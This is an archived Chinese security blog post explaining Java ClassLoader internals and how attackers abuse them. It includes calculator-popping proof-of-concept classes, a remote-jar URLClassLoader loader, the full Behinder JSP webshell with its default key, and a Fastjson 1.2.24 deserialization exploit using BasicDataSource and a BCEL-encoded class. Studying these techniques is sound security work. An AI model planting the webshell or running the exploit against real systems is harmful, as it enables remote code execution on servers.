---
title: Java ClassLoader
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/08/java-classloader
published_at: '2025-08-07'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Java
- ClassLoader
- BCELClassLoader
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:a49acbad5213444406882cc66debb1988607f92fa48e4572fd5ff55cac0939c0
---

> **原文标题**：Java ClassLoader
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/08/java-classloader>
> **发布日期**：2025-08-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Java 是一个依赖于 JVM 的跨平台的开发语言,Java 程序在运行前需要先编译成 class 文件,然后在 Java 类初始化的时候会调用 `java.lang.Classloader` 来加载类字节码, `ClassLoader` 会调用JVM的native方法(`defineClass0/1/2`)来定义一个 java.lang.Class 实例

## Types

启动类加载器(Bootstrap ClassLoader): 这个类加载器负责将 `/lib` 目录下的类库加载到虚拟机内存中,用来加载 java 的核心库,此类加载器并不继承于 `java.lang.ClassLoader`,不能被 java 程序直接调用,代码是使用 C++编写的,是虚拟机自身的一部分

扩展类加载器(Extendsion ClassLoader): 这个类加载器负责加载 `/lib/ext` 目录下的类库,用来加载 java 的扩展库,开发者可以直接使用这个类加载器

应用程序类加载器(Application ClassLoader): 一般情况下这就是系统默认的类加载器,这个类加载器负责加载用户类路径(CLASSPATH)下的类库,编写的java类都是由这个类加载器加载,这个类加载器是 ClassLoader 中的 `getSystemClassLoader()` 方法的返回值,所以也称为系统类加载器

此外还可以加入自己定义的类加载器,需要继承 `java.lang.ClassLoader` 类,自定义的类加载器可以再次嵌套加载自定义的类加载器

## Concept

ClassLoader 的主要作用就是加载类文件,在JVM类加载器中最顶层的是 `Bootstrap ClassLoader`、`Extension ClassLoader`、`Application ClassLoader`,如果类加载时不指定类加载器的情况下,默认会使用 `Application ClassLoader`加载类,`ClassLoader.getSystemClassLoader()` 返回的系统类加载器也是 `Application ClassLoader`

在一些时候获取一个类的类加载器的时候会返回 null 如 `java.io.File.class.getClassLoader()` 将返回一个null对象,因为 `java.io.File` 类在JVM 初始化的时候会被 `Bootstrap ClassLoader` 加载,我们在尝试获取被 `Bootstrap ClassLoader` 类加载器所加载的类的 `ClassLoader` 时候都会返回null

## Core Method

ClassLoader类有如下核心方法：

1.`loadClass` (加载指定的 Java 类)

2.`findClass` (查找指定的Java类)

3.`findLoadedClass`(查找JVM已经加载过的类)

4.`defineClass`(定义一个Java类)

5.`resolveClass` (链接指定的Java类)

## Loading Method

Java 类加载方式分为 `显式` 和 `隐式`,显式即我们通常使用 Java 反射或者 ClassLoader 来动态加载类对象,而隐式指的是 `类名.方法名()` 或者 new 类的实例, `显式` 类加载方式也可以理解为类动态加载,我们可以自定义类加载器去加载任意的类

```java
Class<?> forName(String name)
//可以理解成第二种的封装
Class<?> forName(String name, **boolean** initialize, ClassLoader loader)
//其实在 forName 的时候,构造函数并不会执⾏,即使我们设置 initialize=true,可以将这个“初始化”理解为类的初始化

// 反射加载
Class.forName("com.z3n1th.challenge.Test");

// ClassLoader加载
this.getClass().getClassLoader().loadClass("com.z3n1th.challenge.Test");
```

这里可利用点是 `Class.forName(className)` 默认会初始化被加载类的静态属性和方法,于是可以注入恶意代码

```java
public class Test {
    static {
        try {
            Runtime.getRuntime().exec("calc");
        } catch (IOException e) {
            e.printStackTrace();
        }
    }
}
```

而 `ClassLoader.loadClass()` 默认不会初始化类方法

```java
public class MyTest {
    public  void abc() throws ClassNotFoundException {
        this.getClass().getClassLoader().loadClass("evil.Test");
    }
    public static void main(String[] args) throws Exception{
//        Class.forName("evil.Test");
        MyTest myTest = new MyTest();
        myTest.abc();

    }
}
```

## Loading Process

1.`ClassLoader` 会调用 `public Class loadClass(String name)` 方法加载类

2.调用 `findLoadedClass()` 方法检查类是否已经初始化,如JVM已初始化过该类则直接返回类对象

3.如果创建当前 ClassLoader 时传入了父类加载器(`new ClassLoader(父类加载器)`)就使用父类加载器加载类,否则使用JVM的 `Bootstrap ClassLoader` 加载

4.如果上一步无法加载类,那么调用自身的 `findClass()` 方法尝试加载类

5.如果当前的 `ClassLoader` 没有重写了 `findClass()` 方法会直接返回类加载失败异常,如果当前类重写了 `findClass()` 方法并通过传入的类名找到了对应的类字节码则调用 `defineClass()` 方法去JVM中注册该类

6.如果调用 `loadClass()` 的时候传入的 resolve 参数为true 会要调用 `resolveClass()` 方法链接类,默认为false

7.返回一个被JVM加载后的 `java.lang.Class` 类对象

这里看 y4👴的博客结合学习一下双亲委派模型

双亲委派模型工作流程:如果一个类加载器收到了类加载的请求,首先不会自己去尝试加载这个类而是把这个请求委派给父类加载器去完成,每一个层次的加载器都是如此,因此所有的类加载请求都会传给顶层的启动类加载器,只有当父加载器反馈自己无法完成该加载请求(该加载器的搜索范围中没有找到对应的类)时,子加载器才会尝试自己去加载

在 `java.lang.ClassLoader` 的 `loadClass()` 方法中先检查类是否已经被加载过,若没有加载则调用父类加载器的 `loadClass()` 方法,若父加载器为空则默认使用启动类加载器作为父加载器,如果父加载失败则抛出 `ClassNotFoundException` 异常后再调用自己的 `findClass()` 方法进行加载

使用双亲委派模型的好处在于**Java类随着它的类加载器一起具备了一种带有优先级的层次关系**。例如类 `java.lang.Object`,它存在 `rt.jar` 中,无论哪一个类加载器要加载这个类,最终都是委派给处于模型最顶端的 `Bootstrap ClassLoader` 进行加载,因此 Object 类在程序的各种类加载器环境中都是同一个类。相反如果没有双亲委派模型而是由各个类加载器自行加载的话,如果用户编写了一个 `java.lang.Object` 的同名类并放在 ClassPath 中那系统中将会出现多个不同的Object类程序将混乱。因此如果开发者尝试编写一个与 `rt.jar` 类库中重名的 Java 类可以正常编译但是永远无法被加载运行

## Custom ClassLoader

`java.lang.ClassLoader` 是所有的类加载器的父类, `java.lang.ClassLoader` 有非常多的子类加载器,比如我们用于加载 jar 包的 `java.net.URLClassLoader` 其本身通过继承 `java.lang.ClassLoader` 类,重写了 `findClass()` 方法从而实现了加载目录 class 文件甚至是远程资源文件,利用自定义类加载器我们可以在 webshell 中实现加载并调用自己编译的类对象,如本地命令执行漏洞调用自定义类字节码的 native 方法绕过 RASP 检测,也可以用于加密重要的 Java 类字节码

尝试自己写一个弹计算器的 ClassLoader

```java
package org.example;

public class Calc {
    public void calc() throws Exception {
        Runtime.getRuntime().exec("open -a Calculator");
    }
}
```

然后记得执行 javac 一下拿到 class 文件

```bash
javac Calc.java
```

```java
package org.example;

import java.io.IOException;
import java.lang.reflect.Method;
import java.nio.file.*;

public class MyClassLoader extends ClassLoader {
    private final byte[] classBytes;

    public MyClassLoader(String classFilePath) throws IOException {
        this.classBytes = Files.readAllBytes(Paths.get(classFilePath));
    }

    @Override
    protected Class<?> findClass(String name) {
        return defineClass(name, classBytes, 0, classBytes.length);
    }

    public static void main(String[] args) throws Exception {
        String className = "org.example.Calc";
        MyClassLoader loader = new MyClassLoader("/src/main/java/org/example/Calc.class");
        Class<?> clazz = loader.loadClass(className);
        Object instance = clazz.getDeclaredConstructor().newInstance();
        Method method = clazz.getMethod("calc");
        method.invoke(instance);
    }
}
```

这里重写 MyClassLoader 是为了自定义加载 .class 文件,然后从指定路径读取 .class 文件的所有字节传递给 `defineClass()` 方法(流程也跟上面写的一样,因为这里重写了 `findClass()` 方法并通过字节码调用 `defineClass()` 方法去 JVM 中注册该类)

## URLClassLoader

URLClassLoader 继承了 ClassLoader, URLClassLoader 提供了加载远程资源的能力,在写漏洞利用的 payload 或者 webshell 的时候我们可以使用这个特性来加载远程的 jar 来实现远程的类方法调用

Test.java

```java
package org.example;

import java.io.IOException;

public class Test {
    public static Process exec(String cmd) throws IOException {
        return Runtime.getRuntime().exec(cmd);
    }

    public static void main(String[] args) {
        System.out.println("2222");
    }
}
```

然后直接用 mvn 打包个 jar 包就行

```bash
mvn clean package
```

MyURLClassLoader.java

```java
package org.example;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.URL;
import java.net.URLClassLoader;

public class MyURLClassLoader {
    public static void main(String[] args) throws Exception{
        URL url = new URL("http://127.0.0.1/Test.jar");
        URLClassLoader urlClassLoader = new URLClassLoader(new URL[]{url});
        Class test = urlClassLoader.loadClass("org.example.Test");
        Process process = (Process) test.getMethod("exec", String.class).invoke(null, "calc");
        BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(process.getInputStream()));
        String line=null;
        StringBuffer br=new StringBuffer();
        while ((line=bufferedReader.readLine())!=null) {
            br.append(line+"\n");
        }
        System.out.println(br.toString());

    }
}
```

![image.png](./images/01.webp)

这里是动态加载远程 JAR 中的类并调用它的方法,用反射的方式调用 exec 是因为加载的类和方法来自远程 JAR 文件,在编译 MyURLClassLoader 时根本没有这个类的引用

## Class Isolation Loading

类隔离加载机制的出现是为了解决类冲突的问题:在一个项目中不同的 JAR 包可能需要同一个通用 JAR 包的高版本和低版本其中的方法,但是 JVM 只会加载一个版本的 JAR 包,然后如果另一个 JAR 包需要调用高版本的方法的时候因为只加载了低版本的通用 JAR 包然后其实没有特定方法,则会出现 `java.lang.NoSuchMethodError` 的方法

类隔离原理:让每个模块使用独立的类加载器来加载类,这里用到了 Java 的机制之不同类加载器加载的类在 JVM 看来是完全不同的两个类,因为 JVM 中的唯一标识位是 类加载器+类名,通过这种方式就可以同时加载两个不同版本的类,创建类加载器的时候可以指定该类加载的父类加载器,ClassLoader是有隔离机制的,不同的 ClassLoader 可以加载相同的 Class (两者必须是非继承关系),同级 ClassLoader 跨类加载器调用方法时必须使用反射

实现类隔离加载的方法有: 1.JVM 提供一个全局类加载器的接口,然后可以通过直接替换全局类加载器来实现类隔离加载 2.JVM 会选择当前类的类加载器来加载所有该类引用的类

![image.png](./images/02.webp)

那只需要让模块的 main 方法用不同的类加载器加载,那就能实现不同模块分别使用不同的类加载器,那重写类加载器可以首先让自定义的类加载器继承 `java.lang.ClassLoader` 然后重写类加载方法,有 `findClass(String name)` 和 `loadClass(String name)` 这两种重载方法

## JSP Custom ClassLoader

比如 behinder 的 JSP 后门利用的就是自定义类加载实现的,behinder的客户端会将待执行的命令或代码片段通过动态编译成类字节码并加密后传到冰蝎的JSP后门,后门会经过AES解密得到一个随机类名的类字节码,然后调用自定义的类加载器加载,最终通过该类重写的 `equals` 方法实现恶意攻击,其中 equals 方法传入的 `pageContext` 对象是为了便于获取到请求和响应对象,需要注意的是冰蝎的命令执行等参数不会从请求中获取，而是直接插入到了类成员变量中

behinder webshell 示例

```
<%@page import="java.util.*,javax.crypto.*,javax.crypto.spec.*" %>
<%!
    class U extends ClassLoader {

        U(ClassLoader c) {
            super(c);
        }

        public Class g(byte[] b) {
            return super.defineClass(b, 0, b.length);
        }
    }
%>
<%
    if (request.getMethod().equals("POST")) {
        String k = "e45e329feb5d925b";/*该密钥为连接密码32位md5值的前16位，默认连接密码rebeyond*/
        session.putValue("u", k);
        Cipher c = Cipher.getInstance("AES");
        c.init(2, new SecretKeySpec(k.getBytes(), "AES"));
        new U(this.getClass().getClassLoader()).g(c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()))).newInstance().equals(pageContext);
    }
%>
```

## BCEL ClassLoader

这里参考了 P 神的[文章](https://www.leavesongs.com/PENETRATION/where-is-bcel-classloader.html)

### Concept

BCEL的全名应该是 `Apache Commons BCEL`,属于Apache Commons项目下的一个子项目,BCEL库提供了一系列用于分析、创建、修改Java Class文件的API,但这个库是在原生的 JDK 中,位于 `com.sun.org.apache.bcel`,看 P 神的说法是 `Java XML` 功能包含了JAXP规范，而Java中自带的JAXP实现使用了 `Apache Xerces` 和 `Apache Xalan`, `Apache Xalan` 又依赖了BCEL，所以BCEL也被放入了标准库中

JAXP([Java API for XML Processing](https://zh.wikipedia.org/wiki/JAXP)) 是Java定义的一系列接口用于处理XML相关的逻辑,包括DOM、SAX、StAX、XSLT等,`Apache Xalan` 实现了其中XSLT相关的部分包括 `xsltc compiler`

XSLT(扩展样式表转换语言)是一种为可扩展置标语言提供表达形式而设计的计算机语言,主要用于将XML转换成其他格式的数据,是一门动态语言(在 JAVA 终究需要先被编译成 JAVA 然后才运行)

XSLTC Compiler就是一个命令行编译器,可以将一个xsl文件编译成一个class文件或jar文件,编译后的class被称为translet,可以在后续用于对XML文件的转换。其实就是将XSLT的功能转化成了Java代码并优化执行的速度,如果不使用该命令行编译器Java内部也会在运行过程中存在编译的过程

`TemplatesImpl` 是对JAXP标准中 `javax.xml.transform.Templates` 接口的实现,因为"编译"XSL文件实际上核心是动态生成Java字节码,而BCEL正是一个处理字节码的库所以 `Apache Xalan` 是依赖BCEL的

### Usage

BCEL 的包里面有一个类 `com.sun.org.apache.bcel.internal.util.ClassLoader` 这是一个 ClassLoader 但是这个重写了内置的 `ClassLoader#loadClass()` 方法,然后在重写后的方法中,会判断类名是否是 `$$BCEL$$` 开头,如果是的话将会对这个字符串进行decode,具体的算法如下

```java
private static class JavaWriter extends FilterWriter {
   public JavaWriter(Writer out) {
     super(out);
   }

   public void write(int b) throws IOException {
     if(isJavaIdentifierPart((char)b) && (b != ESCAPE_CHAR)) {
       out.write(b);
     } else {
       out.write(ESCAPE_CHAR); // Escape character

       // Special escape
       if(b >= 0 && b < FREE_CHARS) {
         out.write(CHAR_MAP[b]);
       } else { // Normal escape
         char[] tmp = Integer.toHexString(b).toCharArray();

         if(tmp.length == 1) {
           out.write('0');
           out.write(tmp[0]);
         } else {
           out.write(tmp[0]);
           out.write(tmp[1]);
         }
       }
     }
   }

   public void write(char[] cbuf, int off, int len) throws IOException {
     for(int i=0; i < len; i++)
       write(cbuf[off + i]);
   }

   public void write(String str, int off, int len) throws IOException {
     write(str.toCharArray(), off, len);
   }
 }
```

简单理解为是传统字节码的HEX编码,再将反斜线替换成 `$`,默认情况下外层还会加一层GZip压缩,可以简单本地写个 demo 测试一下,先写个 Calc.java

```java
package org.example;

public class Calc {
    static {
        try{
            Runtime.getRuntime().exec("open -a Calculator");
        }catch (Exception e){}
    }
}
```

BCELClassLoader.java

```java
package org.example;

import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.sun.org.apache.bcel.internal.util.ClassLoader;

public class BCELClassLoader {
    public static void main(String[] args) throws Exception {
        JavaClass cls = Repository.lookupClass(Calc.class);
        String code = Utility.encode(cls.getBytes(),true);
        System.out.println(code);

        new ClassLoader().loadClass("$$BCEL$$"+code).newInstance();
    }
}
```

![image.png](./images/03.webp)

)

然后 BCEL 在攻防中最常见的用处就是 Fastjson 的反序列化漏洞了,最常见的早些时期的链子是

- `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`
- `com.sun.rowset.JdbcRowSetImpl`
- `org.apache.tomcat.dbcp.dbcp2.BasicDataSource`

第一个利用链是常规的Java字节码的执行,但是需要开启 `Feature.SupportNonPublicField`,比较鸡肋；
第二个利用链用到的是JNDI注入,利用条件相对较低,但是需要连接远程恶意服务器,在目标不通外网的情况下无法直接利用；
第三个利用链也是一个字节码的利用,但其无需目标额外开启选项,也不用连接外部服务器,利用条件更低。

`BasicDataSource` 的利用原理可以参考这篇[文章](https://kingx.me/Exploit-FastJson-Without-Reverse-Connect.html)

`BasicDataSource` 的 `toString()` 方法会遍历这个类的所有getter并执行，于是通过 `getConnection()->createDataSource()->createConnectionFactory()` 的调用关系，调用到了 `createConnectionFactory` 方法:

```java
protected ConnectionFactory createConnectionFactory() throws SQLException {
       // Load the JDBC driver class
       Driver driverToUse = this.driver;

       if (driverToUse == null) {
           Class<?> driverFromCCL = null;
           if (driverClassName != null) {
               try {
                   try {
                       if (driverClassLoader == null) {
                           driverFromCCL = Class.forName(driverClassName);
                       } else {
                           driverFromCCL = Class.forName(
                                   driverClassName, true, driverClassLoader);
                       }
                       ...
```

在 `createConnectionFactory` 方法中,调用了 `Class.forName(driverClassName, true, driverClassLoader)`,那会在类加载后执行 `static{}` 中的代码,因为 `driverClassLoader` 和 `driverClassName` 都可以通过 fastjson 控制,所以只要找到一个可以利用的恶意类即可,那就直接用上面说过的 BCEL ClassLoader,这里只需要吧 `loadClass()`方法换成 `Class.forName()` 就行

本地测试如下

```xml
<dependencies>
    <dependency>
        <groupId>com.alibaba</groupId>
        <artifactId>fastjson</artifactId>
        <version>1.2.24</version>
    </dependency>
    <dependency>
        <groupId>org.apache.tomcat</groupId>
        <artifactId>dbcp</artifactId>
        <version>6.0.53</version>
    </dependency>
    <dependency>
        <groupId>org.apache.tomcat</groupId>
        <artifactId>tomcat-dbcp</artifactId>
        <version>9.0.8</version>
    </dependency>
</dependencies>
```

exp.java

```java
package org.example;

import com.sun.org.apache.bcel.internal.Repository;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.sun.org.apache.bcel.internal.util.ClassLoader;
import com.alibaba.fastjson.JSON;

public class exp {
    public static void main(String[] args) throws Exception {
        JavaClass cls = Repository.lookupClass(Calc.class);
        String code = Utility.encode(cls.getBytes(),true);
        System.out.println(code);

        //new ClassLoader().loadClass("$$BCEL$$"+code).newInstance();
        String poc = "{\n" +
                "    {\n" +
                //"        \"@type\": \"com.alibaba.fastjson.JSONObject\",\n" +
                "        \"a\": {\n" +
                "            \"@type\": \"org.apache.tomcat.dbcp.dbcp2.BasicDataSource\",\n" +
                "            \"driverClassLoader\": {\n" +
                "                \"@type\": \"com.sun.org.apache.bcel.internal.util.ClassLoader\"\n" +
                "            },\n" +
                "            \"driverClassName\": \"$$BCEL$$" + code + "\"\n" +
                "        }\n" +
                "    }: \"b\"\n" +
                "}";

        JSON.parse(poc);
    }
}
```

![image.png](./images/04.webp)

然后关于在Java 8u251 后 BCEL 消失的原因 P 牛文章说的也很清楚了

![image.png](./images/05.webp)

本文参考链接

[https://github.com/Y4tacker/JavaSec/blob/main/1.%E5%9F%BA%E7%A1%80%E7%9F%A5%E8%AF%86/ClassLoader(%E7%B1%BB%E5%8A%A0%E8%BD%BD%E6%9C%BA%E5%88%B6)/ClassLoader(%E7%B1%BB%E5%8A%A0%E8%BD%BD%E6%9C%BA%E5%88%B6).md](https://github.com/Y4tacker/JavaSec/blob/main/1.%E5%9F%BA%E7%A1%80%E7%9F%A5%E8%AF%86/ClassLoader%28%E7%B1%BB%E5%8A%A0%E8%BD%BD%E6%9C%BA%E5%88%B6%29/ClassLoader%28%E7%B1%BB%E5%8A%A0%E8%BD%BD%E6%9C%BA%E5%88%B6%29.md)

<https://www.javasec.org/javase/ClassLoader/>

<https://www.leavesongs.com/PENETRATION/where-is-bcel-classloader.html>

<https://kingx.me/Exploit-FastJson-Without-Reverse-Connect.html>
